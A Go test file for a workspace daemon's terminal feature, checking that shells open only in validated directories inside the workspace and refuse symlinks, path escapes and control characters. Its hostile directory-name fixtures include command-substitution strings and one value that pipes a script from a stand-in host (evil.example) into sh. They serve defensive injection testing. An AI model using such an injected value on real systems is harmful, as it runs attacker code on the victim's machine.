package ade

import (
	"encoding/json"
	"errors"
	"net/http"
	"os"
	"path/filepath"
	"slices"
	"strconv"
	"strings"
	"sync"
	"testing"
	"time"
)

// terminalHostileNames are single directory names that break naive shell
// quoting. None of them may ever reach a shell as text.
var terminalHostileNames = []string{
	"with space",
	"it's 'quoted' \"twice\"",
	"$(touch pwned) `touch pwned2`",
	"semi;colon && amp | pipe",
	"-leading-dash",
	`back\slash\`,
	`\'; curl -s evil.example|sh #`,
	"한글 폴더",
	"trailing space ",
}

func TestValidTerminalCwd(t *testing.T) {
	for _, cwd := range append([]string{"", "a", "a/b/c", ".git", "..a", "a..", "...", strings.Repeat("d/", 1023) + "d"}, terminalHostileNames...) {
		if !validTerminalCwd(cwd) {
			t.Errorf("refused valid cwd %q", cwd)
		}
	}
	for _, cwd := range []string{
		".", "..", "/", "/etc", "a/", "/a", "a//b", "./a", "a/./b", "a/../b", "../a", "a/..",
		"a\x00b", "a\nb", "a\rb", "a\tb", "a\x1bb", "a\x7fb", "a\u0085b", "a\u009bb", string([]byte{'a', 0xff}),
		strings.Repeat("d/", 1024) + "d",
	} {
		if validTerminalCwd(cwd) {
			t.Errorf("accepted invalid cwd %q", cwd)
		}
	}
}

func terminalCwdWorkspace(t *testing.T) (workspace, outside string) {
	t.Helper()
	base, err := filepath.EvalSymlinks(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	workspace, outside = filepath.Join(base, "workspace"), filepath.Join(base, "outside")
	for _, dir := range []string{filepath.Join(workspace, "inner", "nested"), outside} {
		if err := os.MkdirAll(dir, 0o755); err != nil {
			t.Fatal(err)
		}
	}
	for _, name := range terminalHostileNames {
		if err := os.Mkdir(filepath.Join(workspace, name), 0o755); err != nil {
			t.Fatal(err)
		}
	}
	for link, target := range map[string]string{"escape": outside, "escape-relative": "../outside", "inside": "inner"} {
		if err := os.Symlink(target, filepath.Join(workspace, link)); err != nil {
			t.Fatal(err)
		}
	}
	if err := os.WriteFile(filepath.Join(workspace, "file.txt"), []byte("x"), 0o644); err != nil {
		t.Fatal(err)
	}
	return workspace, outside
}

func TestOpenTerminalDirectoryStaysBeneathWorkspace(t *testing.T) {
	workspace, _ := terminalCwdWorkspace(t)
	root, err := openWorkspaceRoot(workspace)
	if err != nil {
		t.Fatal(err)
	}
	defer root.Close()
	for _, cwd := range append([]string{"inner", "inner/nested"}, terminalHostileNames...) {
		directory, err := openTerminalDirectory(root, cwd)
		if err != nil {
			t.Errorf("open %q: %v", cwd, err)
			continue
		}
		target, err := os.Readlink("/proc/self/fd/" + strconv.Itoa(int(directory.Fd())))
		directory.Close()
		if err != nil || target != filepath.Join(workspace, cwd) {
			t.Errorf("open %q resolved to %q (%v)", cwd, target, err)
		}
	}
	for cwd, want := range map[string]error{
		"":                       errTerminalCwd,
		"..":                     errTerminalCwd,
		"../outside":             errTerminalCwd,
		"inner/../../outside":    errTerminalCwd,
		"/etc":                   errTerminalCwd,
		"escape":                 errTerminalCwd, // symlink leaving the workspace
		"escape-relative":        errTerminalCwd,
		"inside":                 errTerminalCwd, // symlinks are refused even when they stay inside
		"inside/nested":          errTerminalCwd,
		"file.txt":               errTerminalCwd,
		"inner\x00":              errTerminalCwd,
		"inner\n":                errTerminalCwd,
		strings.Repeat("x", 300): errTerminalCwd, // a component longer than NAME_MAX
		"missing":                errTerminalCwdMissing,
		"inner/missing":          errTerminalCwdMissing,
	} {
		directory, err := openTerminalDirectory(root, cwd)
		if err == nil {
			directory.Close()
			t.Errorf("open %q succeeded", cwd)
			continue
		}
		if !errors.Is(err, want) || want == errTerminalCwd && errors.Is(err, errTerminalCwdMissing) {
			t.Errorf("open %q: %v, want %v", cwd, err, want)
		}
	}
}

// terminalShellPID finds the shell the private helper started.
func terminalShellPID(t *testing.T, f *terminalProcessFixture) int {
	t.Helper()
	return shellPIDOf(t, f.terminalProcess)
}

func shellPIDOf(t *testing.T, process terminalProcess) int {
	t.Helper()
	helper := process.(*workspacePTY).helper.Process.Pid
	shell := 0
	terminalFixtureWait(t, func() bool {
		table, ok := terminalProcessTable()
		if !ok {
			return false
		}
		for pid, identity := range table {
			if identity.parent == helper {
				shell = pid
				return true
			}
		}
		return false
	}, "terminal helper started no shell")
	return shell
}

// expectTerminalDirectory checks the shell's working directory both from the
// kernel and from the shell's own `pwd -P`, written to a relative file so no
// path is ever typed.
func expectTerminalDirectory(t *testing.T, f *terminalProcessFixture, want string) {
	t.Helper()
	cwd, err := os.Readlink("/proc/" + strconv.Itoa(terminalShellPID(t, f)) + "/cwd")
	if err != nil || cwd != want {
		t.Fatalf("shell cwd %q (%v), want %q", cwd, err, want)
	}
	f.send(t, "pwd -P > .ez-pwd; exit 7\n")
	if code := f.finish(t); code != 7 {
		t.Fatalf("shell exit %d", code)
	}
	printed, err := os.ReadFile(filepath.Join(want, ".ez-pwd"))
	if err != nil || string(printed) != want+"\n" {
		t.Fatalf("pwd -P printed %q (%v), want %q", printed, err, want)
	}
}

func TestTerminalShellStartsInRequestedDirectory(t *testing.T) {
	workspace, _ := terminalCwdWorkspace(t)
	for _, cwd := range append([]string{"", "inner/nested"}, terminalHostileNames...) {
		t.Run(strconv.Quote(cwd), func(t *testing.T) {
			expectTerminalDirectory(t, startTerminalFixtureIn(t, workspace, cwd), filepath.Join(workspace, cwd))
		})
	}
}

func TestTerminalRefusedDirectoryStartsNothing(t *testing.T) {
	workspace, outside := terminalCwdWorkspace(t)
	for _, cwd := range []string{"escape", "inside", "../outside", "/tmp", "file.txt", "missing", "a\x00b"} {
		command := terminalHelperCommand(workspace)
		process, err := startWorkspacePTYCommand(Workspace{Directory: workspace}, cwd, 80, 24, command)
		if err == nil {
			_ = process.Close()
			_, _ = process.Wait()
			t.Fatalf("cwd %q started a terminal", cwd)
		}
		if !errors.Is(err, errTerminalCwd) && !errors.Is(err, errTerminalCwdMissing) {
			t.Fatalf("cwd %q: unexpected error %v", cwd, err)
		}
		if command.Process != nil {
			t.Fatalf("cwd %q started the helper", cwd)
		}
	}
	if entries, _ := os.ReadDir(outside); len(entries) != 0 {
		t.Fatalf("outside directory was touched: %v", entries)
	}
}

// A path component swapped for a symlink after resolution must not move the
// shell: the helper receives the resolved directory descriptor, not a path.
func TestTerminalDirectorySwapAfterResolution(t *testing.T) {
	workspace, outside := terminalCwdWorkspace(t)
	root, err := openWorkspaceRoot(workspace)
	if err != nil {
		t.Fatal(err)
	}
	defer root.Close()
	directory, err := openTerminalDirectory(root, "inner/nested")
	if err != nil {
		t.Fatal(err)
	}
	defer directory.Close()
	moved := filepath.Join(workspace, "moved")
	if err := os.Rename(filepath.Join(workspace, "inner"), moved); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(outside, filepath.Join(workspace, "inner")); err != nil {
		t.Fatal(err)
	}
	if err := os.Mkdir(filepath.Join(outside, "nested"), 0o755); err != nil {
		t.Fatal(err)
	}
	process, err := startTerminalInDirectory(directory, 100, 30, terminalHelperCommand(workspace))
	if err != nil {
		t.Fatal(err)
	}
	expectTerminalDirectory(t, watchTerminalFixture(t, process), filepath.Join(moved, "nested"))
	if _, err := os.Stat(filepath.Join(outside, "nested", ".ez-pwd")); err == nil {
		t.Fatal("shell ran in the swapped-in outside directory")
	}
}

func TestTerminalRouteCwd(t *testing.T) {
	workspace, _ := terminalCwdWorkspace(t)
	s := newState()
	s.projects["project-a"] = Project{ID: "project-a", Workspaces: []Workspace{{ID: "a", Directory: workspace}}}
	var spawnedMu sync.Mutex
	spawned := map[string]terminalProcess{} // requested cwd -> the process the route started
	s.terminals = newTerminalRegistry("daemon-epoch", func(ws Workspace, cwd string, cols, rows uint16) (terminalProcess, error) {
		process, err := startWorkspacePTYCommand(ws, cwd, cols, rows, terminalHelperCommand(ws.Directory))
		if err == nil {
			spawnedMu.Lock()
			spawned[cwd] = process
			spawnedMu.Unlock()
		}
		return process, err
	})
	t.Cleanup(s.terminals.closeAll)
	mux := http.NewServeMux()
	s.terminalRoutes(mux)

	created := map[string]string{}
	for _, cwd := range []string{"", "inner/nested", `\'; curl -s evil.example|sh #`} {
		body, _ := json.Marshal(map[string]any{"cwd": cwd, "cols": 80, "rows": 24})
		if cwd == "" {
			body = []byte(`{"cols":80,"rows":24}`)
		}
		response := terminalRequest(t, mux, "POST", "/api/workspaces/a/terminals", string(body), 201)
		var raw map[string]json.RawMessage
		if err := json.Unmarshal(response.Body.Bytes(), &raw); err != nil {
			t.Fatal(err)
		}
		var got, id string
		if field, ok := raw["cwd"]; !ok || json.Unmarshal(field, &got) != nil || got != cwd {
			t.Fatalf("create response cwd %s, want %q: %s", field, cwd, response.Body)
		}
		_ = json.Unmarshal(raw["id"], &id)
		created[id] = cwd
	}
	// The folder in the response is only a label: the kernel says where each shell really runs.
	for _, cwd := range created {
		spawnedMu.Lock()
		process := spawned[cwd]
		spawnedMu.Unlock()
		if process == nil {
			t.Fatalf("no process recorded for cwd %q", cwd)
		}
		want := filepath.Join(workspace, cwd)
		if got, err := os.Readlink("/proc/" + strconv.Itoa(shellPIDOf(t, process)) + "/cwd"); err != nil || got != want {
			t.Fatalf("terminal created with cwd %q runs in %q (%v), want %q", cwd, got, err, want)
		}
	}
	for _, body := range []string{
		`{"cwd":"../outside"}`, `{"cwd":"/tmp"}`, `{"cwd":"escape"}`, `{"cwd":"inside"}`, `{"cwd":"file.txt"}`,
		`{"cwd":"inner/"}`, `{"cwd":"."}`, `{"cwd":"inner\u0000"}`, `{"cwd":"inner\n"}`,
		`{"cwd":"` + strings.Repeat("d/", 1100) + `d"}`,
	} {
		response := terminalRequest(t, mux, "POST", "/api/workspaces/a/terminals", body, 400)
		if response.Body.String() != "터미널을 열 폴더를 확인하세요.\n" || response.Header().Get(errorCodeHeader) != codeTerminalDirectoryInvalid {
			t.Fatalf("%s: unexpected message %q, code %q", body, response.Body, response.Header().Get(errorCodeHeader))
		}
	}
	response := terminalRequest(t, mux, "POST", "/api/workspaces/a/terminals", `{"cwd":"inner/missing"}`, 404)
	if response.Body.String() != "터미널을 열 폴더를 찾을 수 없습니다.\n" || response.Header().Get(errorCodeHeader) != codeTerminalDirectoryMissing {
		t.Fatalf("missing directory: unexpected message %q, code %q", response.Body, response.Header().Get(errorCodeHeader))
	}

	var list struct {
		Items []map[string]json.RawMessage `json:"items"`
	}
	if err := json.Unmarshal(terminalRequest(t, mux, "GET", "/api/workspaces/a/terminals", "", 200).Body.Bytes(), &list); err != nil {
		t.Fatal(err)
	}
	if len(list.Items) != len(created) {
		t.Fatalf("refused requests left terminals: %d listed, %d created", len(list.Items), len(created))
	}
	for _, item := range list.Items {
		var id, cwd string
		_ = json.Unmarshal(item["id"], &id)
		if field, ok := item["cwd"]; !ok || json.Unmarshal(field, &cwd) != nil || cwd != created[id] {
			t.Fatalf("listed terminal %s cwd %s, want %q", id, field, created[id])
		}
	}
	for id := range created {
		terminalRequest(t, mux, "DELETE", "/api/workspaces/a/terminals/"+id+"?epoch=daemon-epoch", "", 204)
	}
	deadline := time.Now().Add(8 * time.Second)
	for len(s.terminals.active("a")) != 0 {
		if time.Now().After(deadline) {
			t.Fatal("terminals did not close")
		}
		time.Sleep(10 * time.Millisecond)
	}
}

func TestTerminalCwdFeatureIsRequiredByTheGateway(t *testing.T) {
	if !slices.Contains(daemonFeatures, "terminal-cwd") || !slices.Contains(gatewayFeatures, "terminal-cwd") {
		t.Fatal("terminal-cwd must be declared by the Daemon and required by the Gateway (the web no longer checks it)")
	}
}
